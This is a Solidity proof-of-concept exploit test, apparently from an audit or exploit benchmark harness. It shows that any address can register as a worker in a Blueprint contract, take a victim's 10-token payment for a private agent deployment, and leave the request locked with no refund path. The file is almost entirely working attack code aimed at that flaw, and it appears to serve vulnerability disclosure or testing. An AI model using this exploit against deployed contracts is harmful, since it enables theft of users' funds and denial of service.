// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        // ---- setup: admin configures payment token & costs (normal deployment) ----
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10e18);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        // legit worker registers a public key
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"0201deadbeef");

        // ---- attack: arbitrary attacker registers itself as a "worker" ----
        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey(hex"0201evilkey");
        vm.stopPrank();

        // attacker now appears in the worker list / has a public key
        bool found = false;
        address[] memory workers = blueprint.getWorkerAddresses();
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) found = true;
        }
        assertTrue(found, "attacker not registered as worker");
        assertEq(blueprint.getWorkerPublicKey(attacker), hex"0201evilkey");

        // attacker can also freely overwrite its key (no access control at all)
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"0201evilkey2");
        assertEq(blueprint.getWorkerPublicKey(attacker), hex"0201evilkey2");

        // ---- victim selects attacker as private worker and pays for agent creation ----
        address victim = makeAddr("victim");
        mockToken.mint(victim, 100e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 10e18);
        bytes32 reqId = blueprint.createAgentWithToken(
            projectId, "ipfs://proposal", attacker, "app.crestal.network", address(mockToken)
        );
        vm.stopPrank();

        // victim's tokens were taken by the protocol
        uint256 paid = mockToken.balanceOf(feeWallet);
        assertEq(paid, 10e18, "victim payment not collected");
        assertEq(mockToken.balanceOf(victim), 90e18);

        // deployment is locked to the attacker (Pickup) and attacker never fulfills it
        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(reqId);
        assertTrue(st == BlueprintCore.Status.Pickup, "not picked by attacker");
        assertEq(w, attacker, "attacker not the designated worker");

        // victim cannot reassign, cancel, or refund: no such path exists
        vm.prank(victim);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(projectId, reqId);

        _impact("victim_loss", 10e18);
        _impact("funds_at_risk", 10e18);
        _impact("token_decimals", 18);
        _impact("dos_blocked", 1);
        emit log_named_string("broken_invariant", "any address can register as a worker and receive paid private deployment requests with no refund path");
    }
}
